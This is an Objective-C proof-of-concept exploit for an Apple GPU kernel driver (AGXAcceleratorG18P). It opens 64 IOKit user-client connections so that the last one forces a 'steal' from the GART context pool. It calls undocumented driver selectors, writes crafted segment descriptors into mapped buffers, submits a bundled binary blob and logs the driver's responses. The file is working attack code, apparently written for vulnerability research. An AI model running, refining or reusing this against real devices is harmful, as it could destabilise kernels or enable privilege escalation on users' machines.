#import <Metal/Metal.h>
#import <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdint.h>
#include <string.h>
#include <unistd.h>
#include <mach/mach.h>

// Controlled 64-connection GART context-pool steal PoC.
// 63 fresh connections each consume one slow-path slot (1..63); the 64th enters the steal scan.
// No connection is ever resubmitted after its single submit.

static io_connect_t conns[64];
static uint64_t qids[64];
static uint32_t ridsA[64];
static uint32_t ridsB[64];
static uint64_t vasA[64];
static uint64_t vasB[64];

static void logline(FILE* lf, const char* fmt, ...) {
    char buf[1024]; va_list ap; va_start(ap, fmt); vsnprintf(buf, sizeof(buf), fmt, ap); va_end(ap);
    fprintf(stderr, "%s", buf);
    if (lf) { fprintf(lf, "%s", buf); fflush(lf); }
}

static kern_return_t setupConn(int i, io_service_t svc) {
    io_connect_t c = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 1, &c);
    if (kr != KERN_SUCCESS) return kr;
    conns[i] = c;

    uint8_t qIn[0x410] = {0}, qOut[16] = {0}; size_t qOutSz = 16;
    kern_return_t kr6 = IOConnectCallMethod(c, 6, NULL, 0, qIn, 0x410, NULL, NULL, qOut, &qOutSz);
    uint64_t qid = *(uint64_t*)qOut;
    qids[i] = qid;

    uint64_t nsIn[2] = {0x100, 0x28}; uint8_t nOut[16] = {0}; size_t nOutSz = 16;
    kern_return_t kr14 = IOConnectCallMethod(c, 14, nsIn, 2, NULL, 0, NULL, NULL, nOut, &nOutSz);
    uint64_t nqId = *(uint32_t*)(nOut + 8);

    uint64_t bIn[2] = {qid, nqId};
    kern_return_t kr24 = IOConnectCallMethod(c, 24, bIn, 2, NULL, 0, NULL, NULL, NULL, NULL);

    uint64_t in2[2] = {1, 0x10000}; uint8_t oA[16] = {0}, oB[16] = {0}; size_t sA = 16, sB = 16;
    kern_return_t kr12a = IOConnectCallMethod(c, 12, in2, 2, NULL, 0, NULL, NULL, oA, &sA);
    kern_return_t kr12b = IOConnectCallMethod(c, 12, in2, 2, NULL, 0, NULL, NULL, oB, &sB);
    vasA[i] = *(uint64_t*)oA; ridsA[i] = *(uint32_t*)(oA + 12);
    vasB[i] = *(uint64_t*)oB; ridsB[i] = *(uint32_t*)(oB + 12);
    (void)kr6; (void)kr14; (void)kr24; (void)kr12a; (void)kr12b;
    return kr;
}

static kern_return_t submitOnce(int i, const uint8_t* compA, uint32_t lenA, uint32_t segStart, uint32_t segEnd, uint64_t* statusOut) {
    uint64_t vaA = vasA[i], vaB = vasB[i];
    memset((void*)vaA, 0, 0x4000);
    memset((void*)vaB, 0, 0x400);
    memcpy((void*)vaA, compA, lenA);
    uint8_t* b = (uint8_t*)vaB;
    // type 0 single segment, ctrl=0x80000000 (last), count=1, pair at +0x18/+0x1c
    *(uint32_t*)(b + 8) = 1;
    *(uint32_t*)(b + 12) = 0x80000000;
    *(uint32_t*)(b + 0x18) = segStart;
    *(uint32_t*)(b + 0x1c) = segEnd;

    uint8_t rec[0x40] = {0};
    *(uint32_t*)rec = ridsA[i];
    *(uint32_t*)(rec + 4) = ridsB[i];

    uint64_t si[4] = {qids[i], 0, 1, 0x40};
    uint64_t so[1] = {0};
    uint32_t soc = 1;
    kern_return_t kr = IOConnectCallMethod(conns[i], 25, si, 4, rec, 0x40, so, &soc, NULL, NULL);
    *statusOut = so[0];
    usleep(80 * 1000);
    return kr;
}

int main() {
    NSString *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    FILE* lf = fopen([[docs stringByAppendingPathComponent:@"pool64.log"] UTF8String], "w");
    NSBundle* mb = [NSBundle mainBundle];
    NSData* dA = [NSData dataWithContentsOfFile:[mb pathForResource:@"compA" ofType:@"bin"]];
    const uint8_t* pA = (const uint8_t*)dA.bytes;
    uint32_t lenA = (uint32_t)dA.length;
    logline(lf, "POOL64 begin compA_len=%u\n", lenA);

    io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    logline(lf, "svc=%#x\n", svc);

    int opened = 0, submitted = 0, status0 = 0, nonzero = 0, submitFail = 0;
    for (int i = 0; i < 64; i++) {
        kern_return_t kopen = setupConn(i, svc);
        if (kopen != KERN_SUCCESS) {
            logline(lf, "idx %2d OPEN_FAIL kr=%#x\n", i, kopen);
            break;
        }
        opened++;
        uint64_t st = 0;
        kern_return_t ksub = submitOnce(i, pA, lenA, 0xac, 0x404, &st);
        submitted++;
        if (ksub != KERN_SUCCESS) submitFail++;
        if (st == 0) status0++; else nonzero++;
        logline(lf, "idx %2d open=%#x qid=%llu ridA=%u ridB=%u submit_kr=%#x status=%llu\n",
                i, kopen, (unsigned long long)qids[i], ridsA[i], ridsB[i],
                ksub, (unsigned long long)st);
    }
    logline(lf, "POOL64 summary opened=%d submitted=%d status0=%d nonzero=%d submitFail=%d\n",
            opened, submitted, status0, nonzero, submitFail);
    logline(lf, "POOL64 hold_open_ms=500\n");
    usleep(500 * 1000);
    for (int i = 0; i < 64; i++) if (conns[i]) IOServiceClose(conns[i]);
    logline(lf, "POOL64 closed_all\n");
    fclose(lf);
    return 0;
}
